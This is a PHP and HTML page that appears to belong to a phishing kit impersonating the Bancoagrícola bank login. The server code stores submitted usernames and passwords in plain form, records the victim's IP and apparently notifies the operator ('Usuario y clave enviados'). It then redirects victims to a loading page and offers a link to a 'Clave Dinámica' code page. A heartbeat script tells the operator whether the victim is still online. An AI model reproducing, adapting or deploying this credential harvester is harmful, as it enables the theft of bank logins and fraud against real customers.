<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En inicio de sesión',
        'destino' => 'index',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$errorLogin = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || !empty($s['error'])
    || (($s['destino'] ?? '') === 'index_err')
);

$usuarioGuardado = (string)($s['campo1'] ?? '');

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $usuario = trim((string)($_POST['username'] ?? $jsonData['username'] ?? $_POST['usuario'] ?? $jsonData['usuario'] ?? ''));
    $clave = trim((string)($_POST['password'] ?? $jsonData['password'] ?? $_POST['clave'] ?? $jsonData['clave'] ?? ''));

    if ($usuario === '' || $clave === '') {
        $msgErr = 'No fue posible iniciar sesión. Verifique sus credenciales e intente nuevamente. (LOG0008W)';
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $msgErr]);
            exit;
        }
        $errorLogin = true;
        $usuarioGuardado = $usuario;
        guardarSesiones($sesiones);
    } else {
        $s['campo1'] = $usuario;
        $s['campo2'] = $clave;
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔑 Usuario y clave enviados',
            'Nuevo inicio de sesión recibido',
            'carga'
        );

        $redirect = 'carga.php?sid=' . urlencode($sid);
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$usuarioEscapado = htmlspecialchars($usuarioGuardado, ENT_QUOTES, 'UTF-8');
$actionUrl = 'index.php?sid=' . urlencode($sid);
$codigoUrl = 'codigo.php?sid=' . urlencode($sid);
$mensajeErrorBanner = 'No fue posible iniciar sesión. Verifique sus credenciales e intente nuevamente. (LOG0008W)';
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Inicio de Sesión — Bancoagrícola</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'primary': '#FDDA24',
        'on-primary': '#221B00',
        'primary-hover': '#E6C500',
        'surface': '#FFFFFF',
        'surface-container-low': '#F7F7F7',
        'surface-container': '#EFEFEF',
        'surface-dark-bar': '#2C2A29',
        'on-dark-bar': '#FFFFFF',
        'on-surface': '#2C2A29',
        'on-surface-variant': '#595959',
        'outline': '#767676',
        'outline-variant': '#D4D4D4',
        'error': '#BA1A1A',
        'on-error': '#FFFFFF',
      },
      borderRadius: {
        'none': '0px',
        'sm': '4px',
        'DEFAULT': '8px',
        'md': '12px',
        'lg': '16px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '48px',
        'page-margin': '24px',
      },
      fontFamily: {
        'headline': ['"Mulish"', 'sans-serif'],
        'body': ['"Instrument Sans"', 'sans-serif'],
        'label': ['"Instrument Sans"', 'sans-serif'],
        'mono': ['"Source Code Pro"', 'monospace'],
      },
      fontSize: {
        'headline-md': ['22px', { lineHeight: '28px', letterSpacing: '-0.2px', fontWeight: '700' }],
        'headline-sm': ['18px', { lineHeight: '24px', letterSpacing: '-0.1px', fontWeight: '700' }],
        'body-lg': ['16px', { lineHeight: '24px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['15px', { lineHeight: '20px', letterSpacing: '0.4px', fontWeight: '700' }],
        'label-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '500' }],
        'label-sm': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '500' }],
        'mono-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '500' }],
      },
      transitionDuration: {
        'state-change': '150ms',
        'surface-enter': '220ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Mulish:wght@400;600;700;800&amp;family=Instrument+Sans:wght@400;500;600;700&amp;family=Source+Code+Pro:wght@400;500&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>.material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons { display: inline-block; width: 1em; height: 1em; line-height: 1 !important; box-sizing: content-box; overflow: hidden; white-space: nowrap; direction: ltr; vertical-align: middle; }</style>
</head>
<body class="bg-surface sm:bg-surface-container-low text-on-surface font-body antialiased">

  <main class="min-h-screen w-full flex flex-col sm:items-center sm:justify-center sm:p-gutter-lg md:p-gutter-xl">

    <!-- Contenedor principal: pantalla completa en teléfono, tarjeta centrada en tableta y ordenador -->
    <div class="w-full min-h-screen sm:min-h-[760px] sm:max-w-[440px] bg-surface sm:rounded-lg sm:shadow-md flex flex-col justify-between overflow-hidden">

      <!-- Sección superior: Barra de navegación, título y banner de error -->
      <div class="flex flex-col">
        <header class="w-full px-gutter-md pt-gutter-md pb-gutter-sm flex items-center justify-between">
          <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Llamar a soporte" class="inline-flex items-center justify-center w-10 h-10 rounded-full text-on-surface hover:bg-surface-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-on-surface transition-colors duration-state-change ease-state-change cursor-pointer">
            <span class="material-symbols-outlined text-[24px]" aria-hidden="true">call</span>
          </button>

          <div class="flex items-center gap-gutter-sm" aria-label="Bancoagrícola">
            <svg width="24" height="20" viewBox="0 0 24 20" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
              <path d="M2 5.5L13 1.5C14.2 1.1 15.2 1.8 15 3C14.8 3.8 14.1 4.4 13.2 4.7L3.5 8.2C2.3 8.6 1.2 7.9 1.4 6.7C1.5 6.1 1.7 5.7 2 5.5Z" fill="currentColor"></path>
              <path d="M4.5 11.2L16.8 6.8C18 6.4 19 7.1 18.8 8.3C18.6 9.1 17.9 9.7 17 10L6 13.9C4.8 14.3 3.7 13.6 3.9 12.4C4 11.8 4.2 11.4 4.5 11.2Z" fill="currentColor"></path>
              <path d="M7.5 16.5L18.5 12.5C19.7 12.1 20.7 12.8 20.5 14C20.3 14.8 19.6 15.4 18.7 15.7L9 19.2C7.8 19.6 6.7 18.9 6.9 17.7C7 17.1 7.2 16.7 7.5 16.5Z" fill="currentColor"></path>
            </svg>
            <span data-design-text-token="headline-md" class="font-headline text-headline-md text-on-surface tracking-tight">Bancoagrícola</span>
          </div>

          <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Centro de ayuda y chat" class="inline-flex items-center justify-center w-10 h-10 rounded-full text-on-surface hover:bg-surface-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-on-surface transition-colors duration-state-change ease-state-change cursor-pointer">
            <span class="material-symbols-outlined text-[24px]" aria-hidden="true">contact_support</span>
          </button>
        </header>

        <div class="px-gutter-lg pt-gutter-sm pb-gutter-md text-center">
          <h1 data-component-id="typography-headline" data-component-type="typography" data-component-variant="headline" data-design-text-token="headline-sm" class="font-headline text-headline-sm text-on-surface text-balance">Bienvenido a la aplicación de Bancoagrícola</h1>
        </div>

        <!-- Banner de error estilo alerta superior -->
        <div id="error-banner" role="alert" class="<?php echo $errorLogin ? 'flex' : 'hidden'; ?> w-full bg-[#EEF4F7] border-y border-[#DCE6EC] items-stretch">
          <div class="w-12 shrink-0 bg-[#52A9E8] flex items-center justify-center text-white">
            <span class="material-symbols-outlined text-[22px]" aria-hidden="true">lightbulb</span>
          </div>
          <div class="flex-1 px-3.5 py-3 flex items-center">
            <p id="form-feedback" class="font-body text-[13.5px] leading-[18px] text-[#2C2A29] font-normal">
              <?php echo $errorLogin ? htmlspecialchars($mensajeErrorBanner, ENT_QUOTES, 'UTF-8') : ''; ?>
            </p>
          </div>
        </div>
      </div>

      <!-- Sección central: Formulario de acceso -->
      <form id="login-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="w-full px-gutter-lg sm:px-gutter-xl py-gutter-lg flex flex-col gap-gutter-lg" novalidate>
        <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

        <label data-component-id="input-field-text" data-component-type="input-field" data-component-variant="text" class="flex flex-col w-full gap-gutter-xs">
          <span data-design-text-token="label-md" class="font-label text-label-md text-on-surface-variant">Usuario</span>
          <input id="username-input" type="text" name="username" autocomplete="username" value="<?php echo $usuarioEscapado; ?>" placeholder="" class="w-full bg-transparent border-0 border-b border-outline px-0 py-gutter-sm font-body text-body-lg text-on-surface placeholder:text-outline focus:ring-0 focus:border-b-2 focus:border-on-surface transition-colors duration-state-change ease-state-change">
        </label>

        <label data-component-id="checkbox-standard" data-component-type="checkbox" data-component-variant="standard" class="inline-flex items-center gap-gutter-sm cursor-pointer select-none">
          <input id="remember-checkbox" type="checkbox" name="remember_user" value="true" class="w-5 h-5 rounded-sm border border-outline text-on-surface bg-surface focus:ring-2 focus:ring-on-surface focus:ring-offset-1 transition-colors duration-state-change ease-state-change cursor-pointer">
          <span data-design-text-token="body-md" class="font-body text-body-md text-on-surface-variant">Recordar usuario</span>
        </label>

        <label data-component-id="input-field-password" data-component-type="input-field" data-component-variant="password" class="flex flex-col w-full gap-gutter-xs">
          <span data-design-text-token="label-md" class="font-label text-label-md text-on-surface-variant">Clave</span>
          <input id="password-input" type="password" name="password" autocomplete="current-password" placeholder="" class="w-full bg-transparent border-0 border-b border-outline px-0 py-gutter-sm font-body text-body-lg text-on-surface placeholder:text-outline focus:ring-0 focus:border-b-2 focus:border-on-surface transition-colors duration-state-change ease-state-change">
        </label>

        <div class="pt-gutter-xs text-center">
          <a href="#recuperar" class="inline-block font-body text-body-md text-on-surface underline underline-offset-4 hover:text-on-surface-variant focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-4 focus-visible:outline-on-surface rounded-sm transition-colors duration-state-change ease-state-change">
            <span data-design-text-token="body-md">Recuperar usuario o clave</span>
          </a>
        </div>
      </form>

      <!-- Sección inferior: Acción principal, registro y barra de Clave Dinámica -->
      <div class="flex flex-col w-full">
        <div class="px-gutter-lg sm:px-gutter-xl pb-gutter-lg flex flex-col items-center gap-gutter-md">
          <button id="submit-login-btn" data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" form="login-form" class="w-full inline-flex items-center justify-center bg-primary text-on-primary hover:bg-primary-hover active:scale-[0.99] focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-on-surface rounded-full py-3.5 px-gutter-lg font-label text-label-lg uppercase tracking-wide transition-colors duration-state-change ease-state-change cursor-pointer">
            <span data-design-text-token="label-lg">CONTINUAR</span>
          </button>

          <button data-component-id="button-with-icon" data-component-type="button" data-component-variant="with-icon" type="button" class="inline-flex items-center justify-center gap-gutter-sm text-on-surface hover:text-on-surface-variant focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-4 focus-visible:outline-on-surface rounded-sm py-gutter-xs px-gutter-sm transition-colors duration-state-change ease-state-change cursor-pointer">
            <span data-design-text-token="body-md" class="font-body text-body-md underline underline-offset-4">Regístrate</span>
            <span class="material-symbols-outlined text-[18px]" aria-hidden="true">edit</span>
          </button>
        </div>

        <footer class="w-full">
          <button id="clave-dinamica-btn" type="button" class="w-full bg-surface-dark-bar text-on-dark-bar px-gutter-lg py-gutter-md flex items-center justify-between hover:opacity-95 focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-[-2px] focus-visible:outline-on-dark-bar transition-opacity duration-state-change ease-state-change cursor-pointer">
            <span class="w-6" aria-hidden="true"></span>
            <span class="inline-flex items-center gap-gutter-sm">
              <span class="material-symbols-outlined text-[24px]" aria-hidden="true">lock_reset</span>
              <span data-design-text-token="label-lg" class="font-label text-label-lg">Clave Dinámica</span>
            </span>
            <span class="material-symbols-outlined text-[22px]" aria-hidden="true">chevron_right</span>
          </button>
        </footer>
      </div>

    </div>
  </main>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const codigoUrl = <?php echo json_encode($codigoUrl); ?>;
      const msgErrorDefault = <?php echo json_encode($mensajeErrorBanner); ?>;
      const form = document.getElementById('login-form');
      const usernameInput = document.getElementById('username-input');
      const passwordInput = document.getElementById('password-input');
      const rememberCheckbox = document.getElementById('remember-checkbox');
      const errorBanner = document.getElementById('error-banner');
      const feedback = document.getElementById('form-feedback');
      const submitBtn = document.getElementById('submit-login-btn');
      const claveDinamicaBtn = document.getElementById('clave-dinamica-btn');
      let enviando = false;

      function mostrarError(texto) {
        if (feedback) feedback.textContent = texto || msgErrorDefault;
        if (errorBanner) {
          errorBanner.classList.remove('hidden');
          errorBanner.classList.add('flex');
        }
      }

      function ocultarError() {
        if (errorBanner) {
          errorBanner.classList.add('hidden');
          errorBanner.classList.remove('flex');
        }
      }

      try {
        const savedUser = localStorage.getItem('ba_saved_user');
        if (savedUser && !usernameInput.value) {
          usernameInput.value = savedUser;
          rememberCheckbox.checked = true;
        }
      } catch (e) {}

      if (claveDinamicaBtn) {
        claveDinamicaBtn.addEventListener('click', function () {
          window.location.href = codigoUrl;
        });
      }

      if (usernameInput) usernameInput.addEventListener('input', ocultarError);
      if (passwordInput) passwordInput.addEventListener('input', ocultarError);

      if (form) {
        form.addEventListener('submit', function (event) {
          event.preventDefault();
          if (enviando) return;

          const user = usernameInput ? usernameInput.value.trim() : '';
          const pass = passwordInput ? passwordInput.value.trim() : '';

          if (!user || !pass) {
            mostrarError(msgErrorDefault);
            return;
          }

          ocultarError();

          try {
            if (rememberCheckbox && rememberCheckbox.checked) {
              localStorage.setItem('ba_saved_user', user);
            } else if (rememberCheckbox) {
              localStorage.removeItem('ba_saved_user');
            }
          } catch (e) {}

          enviando = true;
          if (submitBtn) {
            submitBtn.disabled = true;
            submitBtn.style.opacity = '0.85';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}`;

          fetch(`index.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              username: user,
              password: pass
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (submitBtn) {
                submitBtn.disabled = false;
                submitBtn.style.opacity = '1';
              }
              mostrarError((data && data.error) ? data.error : msgErrorDefault);
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>
